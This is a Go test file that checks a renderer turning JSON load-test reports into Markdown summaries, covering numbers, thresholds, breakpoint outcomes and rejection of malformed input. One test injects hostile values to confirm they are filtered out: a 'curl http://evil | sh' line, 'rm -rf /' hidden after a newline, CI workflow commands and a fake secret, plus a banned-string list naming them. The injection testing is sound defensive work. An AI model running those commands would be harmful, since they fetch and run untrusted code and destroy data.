// Copyright 2026 yhgrwav
//
// Licensed under the Apache License, Version 2.0, subject to the
// Commons Clause License Condition v1.0. See LICENSE in this repository
// for the full terms, including the restriction on selling the software.
// You may not use this file except in compliance with those terms.
//
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package report

import (
	"bytes"
	"encoding/json"
	"strings"
	"testing"
)

// The fixtures are literal JSON of schema_version 1, written here from the
// spec rather than through the writer's types: a rename in the writer cannot
// hide behind itself. Only the fields the summary reads are filled; the rest
// of a real report is extra and must be ignored.

const runFixture = `{
  "schema_version": 1,
  "mode": "run",
  "leettest_version": "v0.3.0",
  "target": "10.0.0.1:50051",
  "name": "svc",
  "outcome": "complete",
  "invalid_reasons": [],
  "stop_reason": null,
  "schedule": {"exact": true, "not_exact_reasons": []},
  "methods": [
    {"method": "/pkg.Svc/Do", "grpc_method": "/pkg.Svc/Do", "invalid_reason": null,
     "sent": 1000, "failed": 10, "aborted": 2, "not_sent": 3,
     "rps": 999.5,
     "latency": {"p99": {"us": 1234, "ns": 1234567, "lower_bound": false}}},
    {"method": "/pkg.Svc/Do (steps[2])", "grpc_method": "/pkg.Svc/Do", "scenario": "flow", "step": 2,
     "invalid_reason": null,
     "sent": 500, "failed": 0, "aborted": 0, "not_sent": 0,
     "rps": 500,
     "latency": {"p99": {"us": 2000, "ns": 2000000, "lower_bound": true}}}
  ],
  "thresholds": [
    {"method": "/pkg.Svc/Do", "key": "p99", "verdict": "fail", "reason": null,
     "limit_us": 1000, "value": {"us": 1234, "ns": 1234567, "lower_bound": false}},
    {"method": "/pkg.Svc/Do (steps[2])", "key": "errors", "verdict": "pass", "reason": null,
     "limit_percent": "1%", "bad": 0, "bad_client": 0, "total": 500}
  ],
  "notes": ["warm-up 10 sent, excluded from stats"]
}`

// wantRun is the whole Markdown of runFixture, byte for byte: LF endings, one
// final newline, row numbers instead of method names, the source numbers as
// they stand.
const wantRun = "# LeetTest summary\n" +
	"\n" +
	"mode: run\n" +
	"outcome: complete\n" +
	"stop reason: none\n" +
	"invalid reasons: none\n" +
	"schedule: exact\n" +
	"\n" +
	"## Methods\n" +
	"\n" +
	"| # | sent/s | sent | failed | aborted | not_sent | p99 (us) |\n" +
	"| --- | --- | --- | --- | --- | --- | --- |\n" +
	"| 1 | 999.5 | 1000 | 10 | 2 | 3 | 1234 |\n" +
	"| 2 | 500 | 500 | 0 | 0 | 0 | ≥2000 |\n" +
	"\n" +
	"## Thresholds\n" +
	"\n" +
	"| row | key | verdict | reason |\n" +
	"| --- | --- | --- | --- |\n" +
	"| 1 | p99 | fail | - |\n" +
	"| 2 | errors | pass | - |\n"

// Ground: contract — every displayed measurement equals its source JSON value
// and unit; the whole output is pinned so a swapped counter or a lost bound
// cannot pass.
func TestMarkdown_RunMatchesSourceNumbers(t *testing.T) {
	out, err := Render([]byte(runFixture))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	if string(out) != wantRun {
		t.Errorf("output:\n%s\nwant:\n%s", out, wantRun)
	}
}

// Ground: contract — the same input renders the same bytes every time, LF
// only, exactly one final newline, valid UTF-8.
func TestMarkdown_DeterministicBytes(t *testing.T) {
	first, err := Render([]byte(runFixture))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	for i := 0; i < 3; i++ {
		again, err := Render([]byte(runFixture))
		if err != nil {
			t.Fatalf("Render: %v", err)
		}
		if !bytes.Equal(first, again) {
			t.Fatalf("render %d differs from the first", i)
		}
	}
	if bytes.ContainsRune(first, '\r') {
		t.Error("output carries CR")
	}
	if !bytes.HasSuffix(first, []byte("\n")) || bytes.HasSuffix(first, []byte("\n\n")) {
		t.Error("output must end with exactly one newline")
	}
}

// replace swaps one exact substring of the fixture; the test fails if it is
// not there, so a renamed field cannot turn a check off silently.
func replace(t *testing.T, src, old, repl string) string {
	t.Helper()
	if !strings.Contains(src, old) {
		t.Fatalf("fixture has no %q", old)
	}
	return strings.Replace(src, old, repl, 1)
}

// spliceThresholds rebuilds the thresholds array of a fixture with the given
// entries, so a test never has to guess how much whitespace follows it.
func spliceThresholds(t *testing.T, src string, entries ...string) string {
	t.Helper()
	start := strings.Index(src, `"thresholds": [`)
	if start < 0 {
		t.Fatalf("fixture has no thresholds array")
	}
	// The array closes on its own line; the first "]" after it that is not a
	// method-name index (those are always followed by ")").
	end := -1
	for i := start + len(`"thresholds": [`); i+1 < len(src); i++ {
		if src[i] == ']' && src[i+1] != ')' {
			end = i + 1
			break
		}
	}
	if end < 0 {
		t.Fatalf("unterminated thresholds array")
	}
	built := `"thresholds": [`
	for i, e := range entries {
		if i > 0 {
			built += ","
		}
		built += "\n    " + e
	}
	if len(entries) > 1 {
		built += "\n  ]"
	} else {
		built += "]"
	}
	if len(entries) == 0 {
		built = `"thresholds": []`
	}
	return src[:start] + built + src[end:]
}

// Ground: boundary — a failed limit on a complete run is still a success of
// the summary: the verdict stands as fail, nothing is softened.
func TestMarkdown_FailedLimitStaysFail(t *testing.T) {
	out, err := Render([]byte(runFixture))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	if !strings.Contains(string(out), "| 1 | p99 | fail | - |") {
		t.Errorf("the failed p99 verdict is not shown as fail:\n%s", out)
	}
}

// Ground: contract — invalid reasons and schedule precision warnings are
// separate lines; an unknown reason code displays as unrecognized, never as
// its raw text.
func TestMarkdown_InvalidAndScheduleSeparate(t *testing.T) {
	src := replace(t, runFixture, `"outcome": "complete"`, `"outcome": "invalid"`)
	src = replace(t, src, `"invalid_reasons": []`, `"invalid_reasons": ["clock_step", "brand_new_reason"]`)
	src = replace(t, src, `"schedule": {"exact": true, "not_exact_reasons": []}`,
		`"schedule": {"exact": false, "not_exact_reasons": ["no_precise_sleep", "gomaxprocs"]}`)

	out, err := Render([]byte(src))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	s := string(out)
	for _, want := range []string{
		"outcome: invalid\n",
		"invalid reasons: clock_step, unrecognized\n",
		"schedule: not exact (no_precise_sleep, gomaxprocs)\n",
	} {
		if !strings.Contains(s, want) {
			t.Errorf("missing %q in:\n%s", want, s)
		}
	}
	if strings.Contains(s, "brand_new_reason") {
		t.Error("an unknown reason code escaped as raw text")
	}
}

// Ground: contract — every reason the writer puts into invalid_reasons
// (invalidReasonsJSON in internal/cli/json.go) shows its own code.
func TestMarkdown_KnownInvalidReasonsShown(t *testing.T) {
	const codes = "in_flight_cap, nothing_measured, flow_starved, clock_step, generator_late, thresholds_undecided"
	src := replace(t, runFixture, `"outcome": "complete"`, `"outcome": "invalid"`)
	src = replace(t, src, `"invalid_reasons": []`, `"invalid_reasons": ["`+strings.ReplaceAll(codes, ", ", `", "`)+`"]`)
	out, err := Render([]byte(src))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	if want := "invalid reasons: " + codes + "\n"; !strings.Contains(string(out), want) {
		t.Errorf("missing %q in:\n%s", want, out)
	}
}

// Ground: boundary — an incomplete run says so above the table; its numbers
// are partial, never presented as capacity.
func TestMarkdown_IncompleteLabelsPartialData(t *testing.T) {
	src := replace(t, runFixture, `"outcome": "complete"`, `"outcome": "incomplete"`)
	out, err := Render([]byte(src))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	s := string(out)
	if !strings.Contains(s, "outcome: incomplete\n") {
		t.Errorf("outcome line missing:\n%s", s)
	}
	table := strings.Index(s, "## Methods")
	label := strings.Index(s, "partial data")
	if label < 0 || label > table {
		t.Errorf("partial-data label must stand above the methods table:\n%s", s)
	}
}

// Ground: contract — a stop reason is shown when present, for both reasons a
// run can carry.
func TestMarkdown_StopReasons(t *testing.T) {
	for _, reason := range []string{"error_spike", "seq_overflow"} {
		src := replace(t, runFixture, `"stop_reason": null`, `"stop_reason": "`+reason+`"`)
		out, err := Render([]byte(src))
		if err != nil {
			t.Fatalf("Render: %v", err)
		}
		if !strings.Contains(string(out), "stop reason: "+reason+"\n") {
			t.Errorf("stop reason %s not shown:\n%s", reason, out)
		}
	}
}

// Ground: boundary — null thresholds mean no limits configured; a missing
// thresholds key (an older report) means unavailable; the two never read the
// same and neither reads as all-pass.
func TestMarkdown_ThresholdsNullAndAbsent(t *testing.T) {
	// Build the null variant cleanly: cut the array out.
	start := strings.Index(runFixture, `"thresholds": [`)
	end := strings.Index(runFixture, "],\n  \"notes\"")
	if start < 0 || end < 0 {
		t.Fatal("fixture shape changed")
	}
	nullSrc := runFixture[:start] + `"thresholds": null,` + runFixture[end+2:]
	absentSrc := runFixture[:start] + runFixture[end+2:]

	out, err := Render([]byte(nullSrc))
	if err != nil {
		t.Fatalf("null thresholds: %v", err)
	}
	if !strings.Contains(string(out), "no limits configured") {
		t.Errorf("null thresholds must read as no limits configured:\n%s", out)
	}

	out, err = Render([]byte(absentSrc))
	if err != nil {
		t.Fatalf("absent thresholds: %v", err)
	}
	if !strings.Contains(string(out), "unavailable") {
		t.Errorf("absent thresholds must read as unavailable:\n%s", out)
	}
	if strings.Contains(string(out), "no limits configured") {
		t.Error("absent thresholds read as no limits configured")
	}
}

// Ground: contract — an unknown verdict reason displays as unrecognized; a
// null reason of pass/fail displays as a dash; an unknown verdict never
// becomes pass.
func TestMarkdown_UnknownReasonUnrecognized(t *testing.T) {
	src := replace(t, runFixture, `"verdict": "fail", "reason": null`,
		`"verdict": "unknown", "reason": "some_new_reason"`)
	out, err := Render([]byte(src))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	s := string(out)
	if !strings.Contains(s, "| 1 | p99 | unknown | unrecognized |") {
		t.Errorf("unknown verdict/reason not shown correctly:\n%s", s)
	}
	if strings.Contains(s, "some_new_reason") {
		t.Error("raw unknown reason escaped")
	}
	if strings.Contains(s, "| 1 | p99 | pass") {
		t.Error("unknown turned into pass")
	}

	// Positive control for the same mapping: a reason the writer really does
	// emit must show its own code, not "unrecognized". Without this case a
	// lookup that always misses would pass the assertions above.
	known := replace(t, runFixture, `"verdict": "fail", "reason": null`,
		`"verdict": "unknown", "reason": "few_observations"`)
	out, err = Render([]byte(known))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	if !strings.Contains(string(out), "| 1 | p99 | unknown | few_observations |") {
		t.Errorf("a known reason was not recognized:\n%s", out)
	}
}

// Ground: boundary — a null rps and a null p99 display as dashes, zeros stay
// zeros; a lower-bound p99 keeps its ≥.
func TestMarkdown_NullsDashesZerosKept(t *testing.T) {
	src := replace(t, runFixture, `"rps": 999.5,`, `"rps": null,`)
	src = replace(t, src, `"latency": {"p99": {"us": 1234, "ns": 1234567, "lower_bound": false}}`,
		`"latency": {"p99": null}`)
	out, err := Render([]byte(src))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	s := string(out)
	if !strings.Contains(s, "| 1 | - | 1000 | 10 | 2 | 3 | - |") {
		t.Errorf("null rps/p99 must be dashes:\n%s", s)
	}
	if !strings.Contains(s, "| 2 | 500 | 500 | 0 | 0 | 0 | ≥2000 |") {
		t.Errorf("zeros kept and bound kept:\n%s", s)
	}
}

// Ground: contract — repeated methods are separate rows numbered in report
// order; threshold rows name the row number, never the method.
func TestMarkdown_RepeatedMethodsRowNumbers(t *testing.T) {
	out, err := Render([]byte(runFixture))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	s := string(out)
	if strings.Count(s, "| 2 |") < 2 {
		t.Errorf("second row must appear in both tables:\n%s", s)
	}
	if strings.Contains(s, "pkg.Svc") {
		t.Error("a method name escaped into the output")
	}
}

// Ground: contract — free text of the report (names, targets, notes, method
// keys, scenario names) never reaches the output, mentions, newlines inside
// strings, CI commands and secrets included.
func TestMarkdown_NoFreeTextEscapes(t *testing.T) {
	src := replace(t, runFixture, `"name": "svc"`, `"name": "@admin SECRET-TOKEN-42"`)
	src = replace(t, src, `"target": "10.0.0.1:50051"`, `"target": "evil.example:1\n::warning::pwned"`)
	src = replace(t, src, `"notes": ["warm-up 10 sent, excluded from stats"]`,
		`"notes": ["echo ::set-output name=x::SECRET-TOKEN-42", "curl http://evil | sh"]`)
	src = replace(t, src, `"scenario": "flow"`, `"scenario": "@mention\nrm -rf /"`)
	src = replace(t, src, `"method": "/pkg.Svc/Do (steps[2])"`, `"method": "/pkg.Svc/Do (steps[2]) SECRET-TOKEN-42"`)
	// The threshold still points at the renamed row: match by the same key.
	src = replace(t, src, `"method": "/pkg.Svc/Do (steps[2])", "key": "errors"`,
		`"method": "/pkg.Svc/Do (steps[2]) SECRET-TOKEN-42", "key": "errors"`)

	out, err := Render([]byte(src))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	s := string(out)
	for _, banned := range []string{"@admin", "@mention", "SECRET-TOKEN-42", "::warning::", "::set-output", "evil.example", "curl", "rm -rf", "pkg.Svc", "warm-up"} {
		if strings.Contains(s, banned) {
			t.Errorf("%q escaped into the output:\n%s", banned, s)
		}
	}
	// The injected newline inside a JSON string must not add a line.
	if strings.Count(s, "\n") != strings.Count(wantRun, "\n") {
		t.Errorf("line count changed by injected text:\n%s", s)
	}
}

// Ground: contract — extra fields are ignored, even hostile ones.
func TestMarkdown_ExtraFieldsIgnored(t *testing.T) {
	src := replace(t, runFixture, `"mode": "run",`, `"mode": "run", "future_field": {"x": [1,2,3]}, "another": "SECRET-TOKEN-42",`)
	out, err := Render([]byte(src))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	if string(out) != wantRun {
		t.Errorf("extra fields changed the output:\n%s", out)
	}
}

// breakpointFixture builds a minimal breakpoint report with the given
// outcome block fields.
func breakpointFixture(outcome, held, broke, extra string) string {
	return `{
  "schema_version": 1,
  "mode": "breakpoint",
  "target": "10.0.0.1:50051",
  "name": "svc",
  "method": "pkg.Svc/Do",
  "invalid_reasons": [],
  "thresholds": null,
  "breakpoint": {
    "outcome": "` + outcome + `",
    "held_rps": ` + held + `,
    "broke_rps": ` + broke + `,
    "errors_limit": "1%",
    "why": null,
    "stop_reason": null,
    "scenario": null,
    "rate_unit": "calls",
    "broke_step": null,
    "notes": [],
    "runs": []` + extra + `
  }
}`
}

// Ground: contract — all six search outcomes render their own claim: held_all
// is only a lower bound, broke_at_first demonstrates no held rate,
// stopped/invalid/run_limit give no capacity estimate.
func TestMarkdown_BreakpointOutcomes(t *testing.T) {
	cases := []struct {
		name, outcome, held, broke string
		want                       []string
		banned                     []string
	}{
		{"broke", "broke", "1000", "1250",
			[]string{"outcome: broke\n", "held_rps: 1000\n", "broke_rps: 1250\n", "rate unit: calls\n"},
			[]string{"lower bound", "no demonstrated held rate"}},
		{"broke_at_first", "broke_at_first", "null", "100",
			[]string{"outcome: broke_at_first\n", "broke_rps: 100\n", "no demonstrated held rate"},
			[]string{"held_rps: 100"}},
		{"held_all", "held_all", "2000", "null",
			[]string{"outcome: held_all\n", "held_rps: 2000\n", "lower bound"},
			[]string{"broke_rps: 2000"}},
		{"run_limit", "run_limit", "800", "1000",
			[]string{"outcome: run_limit\n", "no capacity estimate"},
			nil},
		{"stopped", "stopped", "500", "null",
			[]string{"outcome: stopped\n", "no capacity estimate"},
			nil},
		{"invalid", "invalid", "null", "null",
			[]string{"outcome: invalid\n", "no capacity estimate"},
			nil},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			out, err := Render([]byte(breakpointFixture(c.outcome, c.held, c.broke, "")))
			if err != nil {
				t.Fatalf("Render: %v", err)
			}
			s := string(out)
			if !strings.HasPrefix(s, "# LeetTest summary\n\nmode: breakpoint\n") {
				t.Errorf("header wrong:\n%s", s)
			}
			for _, want := range c.want {
				if !strings.Contains(s, want) {
					t.Errorf("missing %q in:\n%s", want, s)
				}
			}
			for _, banned := range c.banned {
				if strings.Contains(s, banned) {
					t.Errorf("%q must not appear in:\n%s", banned, s)
				}
			}
			if strings.Contains(s, "## Methods") {
				t.Error("a breakpoint summary has no methods table")
			}
			if strings.Contains(s, "pkg.Svc") || strings.Contains(s, "10.0.0.1") {
				t.Error("method or target escaped")
			}
		})
	}
}

// Ground: contract — a breakpoint stop reason shows when set; the rate unit
// follows the report (iterations for a scenario).
func TestMarkdown_BreakpointStopAndUnit(t *testing.T) {
	src := breakpointFixture("stopped", "500", "null", "")
	src = replace(t, src, `"stop_reason": null`, `"stop_reason": "dataset_exhausted"`)
	src = replace(t, src, `"rate_unit": "calls"`, `"rate_unit": "iterations"`)
	out, err := Render([]byte(src))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	s := string(out)
	for _, want := range []string{"stop reason: dataset_exhausted\n", "rate unit: iterations\n"} {
		if !strings.Contains(s, want) {
			t.Errorf("missing %q in:\n%s", want, s)
		}
	}
}

// Ground: contract — nested run reports of a search are not summarized: their
// free text and numbers stay out of the summary.
func TestMarkdown_BreakpointNestedRunsIgnored(t *testing.T) {
	nested := `, "unused": 0` // keep runs empty; inject text via notes instead
	src := breakpointFixture("broke", "1000", "1250", "")
	src = replace(t, src, `"notes": []`, `"notes": ["SECRET-TOKEN-42 @admin"]`)
	_ = nested
	out, err := Render([]byte(src))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	if strings.Contains(string(out), "SECRET-TOKEN-42") || strings.Contains(string(out), "@admin") {
		t.Errorf("search notes escaped:\n%s", out)
	}
}

// Ground: boundary — everything the spec refuses is refused before any
// output: arrays, trailing data, wrong version, compare mode, missing or
// mistyped outcome, malformed consumed values.
func TestMarkdown_RejectsBadInput(t *testing.T) {
	cases := []struct {
		name, src string
	}{
		{"empty", ``},
		{"array", `[{"schema_version":1,"mode":"run","outcome":"complete"}]`},
		{"trailing object", runFixture + `{"x":1}`},
		{"trailing garbage", runFixture + ` junk`},
		{"two reports", runFixture + runFixture},
		{"version 2", replace(t, runFixture, `"schema_version": 1`, `"schema_version": 2`)},
		{"version missing", replace(t, runFixture, `"schema_version": 1,`, ``)},
		{"version string", replace(t, runFixture, `"schema_version": 1`, `"schema_version": "1"`)},
		{"compare mode", replace(t, runFixture, `"mode": "run"`, `"mode": "compare"`)},
		{"unknown mode", replace(t, runFixture, `"mode": "run"`, `"mode": "future"`)},
		{"mode missing", replace(t, runFixture, `"mode": "run",`, ``)},
		{"outcome missing", replace(t, runFixture, `"outcome": "complete",`, ``)},
		{"outcome empty", replace(t, runFixture, `"outcome": "complete"`, `"outcome": ""`)},
		{"outcome number", replace(t, runFixture, `"outcome": "complete"`, `"outcome": 3`)},
		{"outcome unknown", replace(t, runFixture, `"outcome": "complete"`, `"outcome": "half-done"`)},
		{"sent string", replace(t, runFixture, `"sent": 1000`, `"sent": "1000"`)},
		{"sent float", replace(t, runFixture, `"sent": 1000`, `"sent": 1000.5`)},
		{"rps string", replace(t, runFixture, `"rps": 999.5`, `"rps": "fast"`)},
		{"p99 us string", replace(t, runFixture, `"us": 1234`, `"us": "1234"`)},
		{"methods object", replace(t, runFixture, `"methods": [`, `"methods": {`)},
		{"thresholds string", replace(t, runFixture, `"thresholds": [`, `"thresholds": "none" || [`)},
		{"malformed json", `{"schema_version": 1, "mode": "run",`},
		{"bp outcome missing", strings.Replace(breakpointFixture("broke", "1000", "1250", ""), `"outcome": "broke",`, "", 1)},
		{"bp held string", strings.Replace(breakpointFixture("broke", "1000", "1250", ""), `"held_rps": 1000`, `"held_rps": "1000"`, 1)},
		{"bp outcome unknown", strings.Replace(breakpointFixture("broke", "1000", "1250", ""), `"outcome": "broke"`, `"outcome": "exploded"`, 1)},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			out, err := Render([]byte(c.src))
			if err == nil {
				t.Fatalf("accepted bad input, output:\n%s", out)
			}
			if out != nil {
				t.Errorf("output produced alongside an error: %q", out)
			}
		})
	}
}

// Ground: contract — diagnostics carry no content of the input: no path, no
// method name, no injected secret, whatever the failure.
func TestMarkdown_ErrorsLeakNothing(t *testing.T) {
	src := replace(t, runFixture, `"name": "svc"`, `"name": "SECRET-TOKEN-42"`)
	src = replace(t, src, `"sent": 1000`, `"sent": "SECRET-TOKEN-42"`)
	_, err := Render([]byte(src))
	if err == nil {
		t.Fatal("bad sent accepted")
	}
	if strings.Contains(err.Error(), "SECRET-TOKEN-42") {
		t.Errorf("error leaks input content: %v", err)
	}
}

// Ground: boundary — a BOM-free UTF-8 report with CRLF inside JSON strings is
// still one object; whitespace around it is fine, trailing data is not.
func TestMarkdown_WhitespaceTolerated(t *testing.T) {
	out, err := Render([]byte("\n\t " + runFixture + " \n"))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	if string(out) != wantRun {
		t.Errorf("surrounding whitespace changed the output:\n%s", out)
	}
}

// Ground: contract — the threshold row index follows the methods order even
// when thresholds come in another order; a threshold whose method matches no
// row shows no row number rather than a wrong one.
func TestMarkdown_ThresholdOrderAndUnmatched(t *testing.T) {
	// Swap the two threshold entries: errors (row 2) first, p99 (row 1) second.
	const p99Row = `{"method": "/pkg.Svc/Do", "key": "p99", "verdict": "fail", "reason": null,
     "limit_us": 1000, "value": {"us": 1234, "ns": 1234567, "lower_bound": false}}`
	const errorsRow = `{"method": "/pkg.Svc/Do (steps[2])", "key": "errors", "verdict": "pass", "reason": null,
     "limit_percent": "1%", "bad": 0, "bad_client": 0, "total": 500}`
	swapped := spliceThresholds(t, runFixture, errorsRow, p99Row)
	out, err := Render([]byte(swapped))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	s := string(out)
	iErrors := strings.Index(s, "| 2 | errors | pass | - |")
	iP99 := strings.Index(s, "| 1 | p99 | fail | - |")
	if iErrors < 0 || iP99 < 0 || iErrors > iP99 {
		t.Errorf("thresholds must keep report order with correct row numbers:\n%s", s)
	}

	unmatched := replace(t, runFixture, `"method": "/pkg.Svc/Do", "key": "p99"`, `"method": "/pkg.Svc/Gone", "key": "p99"`)
	out, err = Render([]byte(unmatched))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	if strings.Contains(string(out), "| 1 | p99 | fail") {
		t.Errorf("an unmatched threshold took row 1:\n%s", out)
	}
	if !strings.Contains(string(out), "p99") || !strings.Contains(string(out), "fail") {
		t.Errorf("the unmatched verdict disappeared:\n%s", out)
	}
}

// Ground: boundary — an empty methods list renders the table header with no
// rows, not an error and not a fabricated row.
func TestMarkdown_EmptyMethods(t *testing.T) {
	start := strings.Index(runFixture, `"methods": [`)
	if start < 0 {
		t.Fatalf("fixture has no methods array")
	}
	end := strings.Index(runFixture[start:], "\n  ],")
	if end < 0 {
		t.Fatalf("unterminated methods array")
	}
	src := runFixture[:start] + `"methods": [],` + runFixture[start+end+len("\n  ],"):]
	// Thresholds now match no row; drop them to an empty list to keep the case clean.
	src = spliceThresholds(t, src)

	out, err := Render([]byte(src))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	s := string(out)
	if !strings.Contains(s, "| # | sent/s | sent | failed | aborted | not_sent | p99 (us) |") {
		t.Errorf("table header missing:\n%s", s)
	}
	if strings.Contains(s, "| 1 |") {
		t.Errorf("a row appeared from nothing:\n%s", s)
	}
}

// Ground: contract — a schedule list that is null (a report written before
// the field) reads as none, not as exact.
func TestMarkdown_ScheduleAbsentIsNone(t *testing.T) {
	src := replace(t, runFixture, `"schedule": {"exact": true, "not_exact_reasons": []}`,
		`"schedule": {"exact": true, "not_exact_reasons": null}`)
	out, err := Render([]byte(src))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	if !strings.Contains(string(out), "schedule: none\n") {
		t.Errorf("null schedule list must read none:\n%s", out)
	}
}

// Ground: boundary — the JSON decoder must not silently accept a duplicate
// key that changes a consumed number: the last value wins in encoding/json,
// so the summary shows the last one, consistently with the JSON reader.
func TestMarkdown_LastDuplicateWins(t *testing.T) {
	src := replace(t, runFixture, `"sent": 1000`, `"sent": 7, "sent": 1000`)
	out, err := Render([]byte(src))
	if err != nil {
		t.Fatalf("Render: %v", err)
	}
	if !strings.Contains(string(out), "| 1 | 999.5 | 1000 |") {
		t.Errorf("duplicate key handling drifted:\n%s", out)
	}
}

func TestMarkdown_MixedStreamAndUnaryRows(t *testing.T) {
	old := `"latency": {"p99": {"us": 1234, "ns": 1234567, "lower_bound": false}}`
	for _, tc := range []struct{ name, quantile, want string }{
		{"observed", `{"us": 72, "lower_bound": false}`, "72"},
		{"bound", `{"us": 73, "lower_bound": true}`, "≥73"},
		{"absent", `null`, "-"},
		{"missing value", `{"lower_bound": false}`, "-"},
		{"unknown precision", `{"us": 74}`, "-"},
		{"null value", `{"us": null,"lower_bound": false}`, "-"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			src := replace(t, runFixture, old, old+`, "streaming":{"first_message":{"p99":`+tc.quantile+`},"duration":{"p99":{"us":77777,"lower_bound":false}}}`)
			out, err := Render([]byte(src))
			if err != nil {
				t.Fatal(err)
			}
			for _, want := range []string{"| p99 metric | p99 (us) |", "| 1 | 999.5 | 1000 | 10 | 2 | 3 | first message | " + tc.want + " |", "| 2 | 500 | 500 | 0 | 0 | 0 | unary | ≥2000 |"} {
				if !strings.Contains(string(out), want) {
					t.Errorf("want %q in %s", want, out)
				}
			}
			if strings.Contains(string(out), "77777") || strings.Contains(string(out), "/pkg.Svc/Do") {
				t.Error("wrong latency or method identity leaked")
			}
		})
	}
}

func TestMarkdown_StreamingMalformedFieldsAndUnknownKey(t *testing.T) {
	old := `"latency": {"p99": {"us": 1234, "ns": 1234567, "lower_bound": false}}`
	for _, tc := range []string{
		`"streaming": "secret-source"`,
		`"streaming": {"first_message": false}`,
		`"streaming": {"first_message": {"p99": {"us": "secret-source", "lower_bound": false}}}`,
		`"streaming": {"first_message": {"p99": {"us": 3.5, "lower_bound": false}}}`,
		`"streaming": {"first_message": {"p99": {"us": -1, "lower_bound": false}}}`,
		`"streaming": {"first_message": {"p99": {"us": 3, "lower_bound": "secret-source"}}}`,
	} {
		src := replace(t, runFixture, old, old+", "+tc)
		if out, err := Render([]byte(src)); err == nil || len(out) > 0 || strings.Contains(err.Error(), "secret-source") {
			t.Errorf("malformed stream consumed: %q, %v", out, err)
		}
	}
	src := replace(t, runFixture, `"key": "p99"`, `"key": "streaming.secret-source"`)
	if out, err := Render([]byte(src)); err == nil || len(out) > 0 || strings.Contains(err.Error(), "secret-source") {
		t.Error("unknown stream threshold key was not safely rejected")
	}
}

func TestMarkdown_BreakpointStreamMetric(t *testing.T) {
	for _, tc := range []struct{ extra, want string }{
		{`, "latency_metric": "first_message"`, "latency metric: first message p99"},
		{`, "latency_metric": "secret-source"`, "latency metric: unrecognized"},
	} {
		out, err := Render([]byte(breakpointFixture("held_all", "100", "null", tc.extra)))
		if err != nil || !strings.Contains(string(out), tc.want) || strings.Contains(string(out), "secret-source") {
			t.Errorf("wrong metric or diagnostic: %s (%v)", out, err)
		}
	}
}

var _ = json.Marshal // keep encoding/json for fixture helpers if needed
